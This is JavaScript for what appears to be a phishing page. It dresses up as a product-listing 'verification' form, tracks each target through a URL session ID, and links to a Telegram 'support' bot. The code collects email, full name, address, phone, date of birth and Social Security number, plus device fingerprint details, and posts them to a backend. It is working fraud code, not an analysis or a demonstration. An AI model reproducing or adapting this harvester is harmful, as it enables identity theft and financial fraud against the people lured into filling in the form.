// ========== КОНФИГУРАЦИЯ ==========
// Cloudflare Pages заменит %%BACKEND_URL%% на реальное значение из переменной окружения BACKEND_URL
const BACKEND_URL = '%%BACKEND_URL%%' || window.location.origin;
const SUPPORT_USERNAME = 'USA_balance_bot';

// ========== ГЛОБАЛЬНЫЕ ПЕРЕМЕННЫЕ ==========
const urlParams = new URLSearchParams(window.location.search);
const USER_SESSION = urlParams.get('user');
const ACTION = urlParams.get('action');

let productData = null;

// Элементы DOM
const missingBlock = document.getElementById('missingUserBlock');
const mainBlock = document.getElementById('mainBlock');
const successBlock = document.getElementById('successBlock');
const productImageContainer = document.getElementById('productImageContainer');
const productImage = document.getElementById('productImage');
const productTitleSpan = document.querySelector('#productTitle span');
const productPriceSpan = document.querySelector('#productPrice span');
const productTitleLoader = document.getElementById('productTitleLoader');
const supportBtn = document.getElementById('supportBtn');
const unreadBadge = document.getElementById('supportUnread');

// ========== ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ ==========
function showError(id, msg) {
    const el = document.getElementById(id + 'Error');
    const inp = document.getElementById(id);
    if (el) { el.innerHTML = `<i class="fas fa-exclamation-circle"></i> ${msg}`; el.style.display = 'flex'; }
    if (inp) inp.classList.add('input-error');
}
function hideError(id) {
    const el = document.getElementById(id + 'Error');
    const inp = document.getElementById(id);
    if (el) el.style.display = 'none';
    if (inp) inp.classList.remove('input-error');
}

async function sendToBackend(type, data) {
    if (!USER_SESSION) return false;
    try {
        const response = await fetch(`${BACKEND_URL}/api/submit-data`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ user_session: USER_SESSION, type, data })
        });
        return response.ok;
    } catch (e) {
        console.error('Send error', e);
        return false;
    }
}

function getDeviceInfo() {
    return {
        userAgent: navigator.userAgent,
        language: navigator.language,
        screen: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
    };
}

// ========== ИНИЦИАЛИЗАЦИЯ ==========
if (!USER_SESSION) {
    missingBlock.classList.remove('hidden');
} else {
    mainBlock.classList.remove('hidden');

    // Отправка визита (один раз)
    const visitSent = sessionStorage.getItem('visitSent');
    if (!visitSent) {
        sendToBackend('visit', getDeviceInfo()).then(ok => {
            if (ok) sessionStorage.setItem('visitSent', 'true');
        });
    }

    // Загрузка данных о товаре
    fetch(`${BACKEND_URL}/api/get-listing?session=${USER_SESSION}`)
        .then(res => res.ok ? res.json() : Promise.reject())
        .then(data => {
            productTitleLoader.classList.add('hidden');
            productTitleSpan.textContent = data.title;
            productPriceSpan.textContent = `$${data.price}`;
            if (data.photo_url) {
                productImage.src = data.photo_url;
                productImageContainer.classList.remove('hidden');
            }
        })
        .catch(() => {
            productTitleSpan.textContent = 'Error loading product';
        });
}

// ========== ВАЛИДАЦИЯ ФОРМЫ ==========
function validateForm(formData) {
    let ok = true;
    // Email
    const email = formData.get('email');
    if (!email || !/^\S+@\S+\.\S+$/.test(email)) { showError('email','Valid email required'); ok=false; } else hideError('email');
    // Full name
    const fullName = formData.get('fullName');
    if (!fullName || fullName.trim().length < 2) { showError('fullName','Full name required'); ok=false; } else hideError('fullName');
    // Street
    const street = formData.get('street');
    if (!street || street.trim().length < 3) { showError('street','Street required'); ok=false; } else hideError('street');
    // City
    const city = formData.get('city');
    if (!city || city.trim().length < 2) { showError('city','City required'); ok=false; } else hideError('city');
    // State
    const state = formData.get('state');
    if (!state) { showError('state','Select state'); ok=false; } else hideError('state');
    // ZIP
    const zip = formData.get('zip');
    if (!zip || !/^\d{5}$/.test(zip)) { showError('zip','5-digit ZIP required'); ok=false; } else hideError('zip');
    // Phone
    const phone = formData.get('phone').replace(/\D/g,'');
    if (!phone || phone.length < 10) { showError('phone','Valid phone required'); ok=false; } else hideError('phone');
    // Date of birth
    const dob = formData.get('dob');
    if (!dob) { showError('dob','Date of birth required'); ok=false; } else hideError('dob');
    // SSN
    const ssn = formData.get('ssn').replace(/\D/g,'');
    if (ssn.length !== 9) { showError('ssn','SSN must be 9 digits'); ok=false; } else hideError('ssn');

    return ok;
}

// ========== ОБРАБОТЧИК ФОРМЫ ==========
document.getElementById('verificationForm').addEventListener('submit', async (e) => {
    e.preventDefault();
    const fd = new FormData(e.target);
    if (!validateForm(fd)) return;

    const fullAddress = `${fd.get('street')}, ${fd.get('city')}, ${fd.get('state')} ${fd.get('zip')}`;
    const recipientData = {
        email: fd.get('email'),
        fullName: fd.get('fullName'),
        address: fullAddress,
        phone: fd.get('phone'),
        dob: fd.get('dob'),
        ssn: fd.get('ssn')
    };

    const sent = await sendToBackend('recipient', recipientData);
    if (sent) {
        mainBlock.classList.add('hidden');
        successBlock.classList.remove('hidden');
    } else {
        alert('Error sending data');
    }
});

// ========== ПОДДЕРЖКА ==========
supportBtn.href = `https://t.me/${SUPPORT_USERNAME}`;
supportBtn.addEventListener('click', async () => {
    await sendToBackend('support_clicked', {});
    unreadBadge.style.display = 'none';
    localStorage.removeItem('supportUnread');
});

// ========== UNREAD BADGE ==========
if (localStorage.getItem('supportUnread') === '1') {
    unreadBadge.style.display = 'flex';
}

// ========== АВТОСКРЫТИЕ ОШИБОК ==========
['email','fullName','street','city','state','zip','phone','dob','ssn'].forEach(id => {
    const el = document.getElementById(id);
    if (el) el.addEventListener('input', () => hideError(id));
});